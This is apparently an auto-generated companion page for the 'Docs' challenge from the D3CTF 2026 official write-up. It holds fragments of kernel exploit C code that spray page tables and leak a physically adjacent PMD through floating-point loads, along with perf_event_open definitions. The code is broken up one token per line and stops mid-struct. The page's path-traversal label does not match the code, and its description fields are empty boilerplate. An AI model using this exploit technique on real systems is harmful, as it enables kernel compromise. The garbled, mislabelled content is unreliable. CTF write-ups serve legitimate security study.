# Docs

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-207EB25F51213909`
> Repository: D-3CTF/D3CTF-2026-Official-Writeup
> Original path: D3CTF-2026-Official-Writeup-EN.pdf
> Source: https://github.com/D-3CTF/D3CTF-2026-Official-Writeup/blob/d6a32270f7a923d66edabc494dd42c0df2e50ff2/D3CTF-2026-Official-Writeup-EN.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** D 3 CTF 2026 Official Writeup EN.pdf
**Difficulty:** 

## Description

Public d 3 ctf 2026 official writeup en.pdf write-up for Docs.

## Concept

Public d 3 ctf 2026 official writeup en.pdf write-up for Docs.

## Objective

Reproduce the documented solution for Docs and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Codeblock

## Tools

netcat, python, gdb, file, radare2, git

## Phases

### analysis: Codeblock

→ → →

```c
307
/* --------------------------------------------------------------------------
*/
308
309
int
main
(
void
)
310
{
311
void
*unmovable;
312
size_t
prespray_size;
313
float_struct_t
*fs;
314
315
srand(time(
NULL
));
316
317
/* ensure float_struct sits at the start of a page */
318
fs = mmap(
NULL
, PAGE_SIZE, PROT_READ | PROT_WRITE,
319
MAP_ANONYMOUS | MAP_PRIVATE,
-1
,
0
);
320
321
/* ------------------------------------------------------------------ *
322
* Step 1: leak a PMD physically adjacent to the unmovable page *
* ------------------------------------------------------------------ */
323
324
325
for
(;;) {
326
puts
(
"it 1"
);
327
prespray_size = ((
unsigned
int
)rand() %
0x100
) +
20
;
328
329
unsigned
long
id =
0
;
330
331
spray_pt((
void
*)PRESPRAY_BASE, prespray_size, &id);
332
333
unmovable = map_unmovable();
334
335
spray_pt((
void
*)SPRAY_BASE, SPRAY_SIZE, &id);
336
337
fld_from_addr((
char
*)unmovable +
0xffe
);
338
fstp_to_addr(fs);
339
340
printf
(
"leaked: %lx\n"
, (
unsigned
long
)fs->payload);
341
342
if
((fs->payload &
0xff
) ==
0x67
) {
343
puts
(
"pt after unmovable"
);
344
break
;
345
}
346
347
fs->payload =
0
;
348
349
unspray_pt((
void
*)PRESPRAY_BASE, prespray_size);
350
unspray_pt((
void
*)SPRAY_BASE, SPRAY_SIZE);
351
unmap_unmovable(unmovable);
352
}
```

**Expected:** 1
#
define
_GNU_SOURCE
2
#
include

3
#
include

4
#
include

5
#
include

6
#
include

7
#
include

8
#
include

9
#
include

10
#
include

11
...
12
/* --------------------------------------------------------------------------
*/
/* Linux perf_event definitions (self-contained, no kernel headers required)
13
*/
14
/* --------------------------------------------------------------------------
*/
15
16
#
ifndef
__NR_perf_event_open
17
#
if
defined(__x86_64__)
18
#
define
__NR_perf_event_open 298
19
#
elif
defined(__i386__)
20
#
define
__NR_perf_event_open 336
21
#
elif
defined(__aarch64__)
22
#
define
__NR_perf_event_open 241
23
#
else
24
#
error
"unsupported architecture"
25
#
endif
26
#
endif
27
28
#
define
PERF_TYPE_SOFTWARE 1
29
#
define
PERF_COUNT_SW_CPU_CLOCK 5
30
31
#
define
PERF_FLAG_FD_CLOEXEC (1UL << 3)
32
33
#
define
PERF_EVENT_IOC_ENABLE _IO(
'$'
, 0)
34
#
define
PERF_EVENT_IOC_DISABLE _IO(
'$'
, 1)
35
36
struct
perf_event_attr
{
37
uint32_t
type;
38
uint32_t
size;
39
uint64_t
config;
40
union
{
41
uint64_t
sample_period;
42
uint64_t
sample_freq;
43
};
44
uint64_t
sample_type

## Source

- Repository: `D-3CTF/D3CTF-2026-Official-Writeup`
- Path: `D3CTF-2026-Official-Writeup-EN.pdf`
- Commit: `d6a32270f7a923d66edabc494dd42c0df2e50ff2`
- URL: https://github.com/D-3CTF/D3CTF-2026-Official-Writeup/blob/d6a32270f7a923d66edabc494dd42c0df2e50ff2/D3CTF-2026-Official-Writeup-EN.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
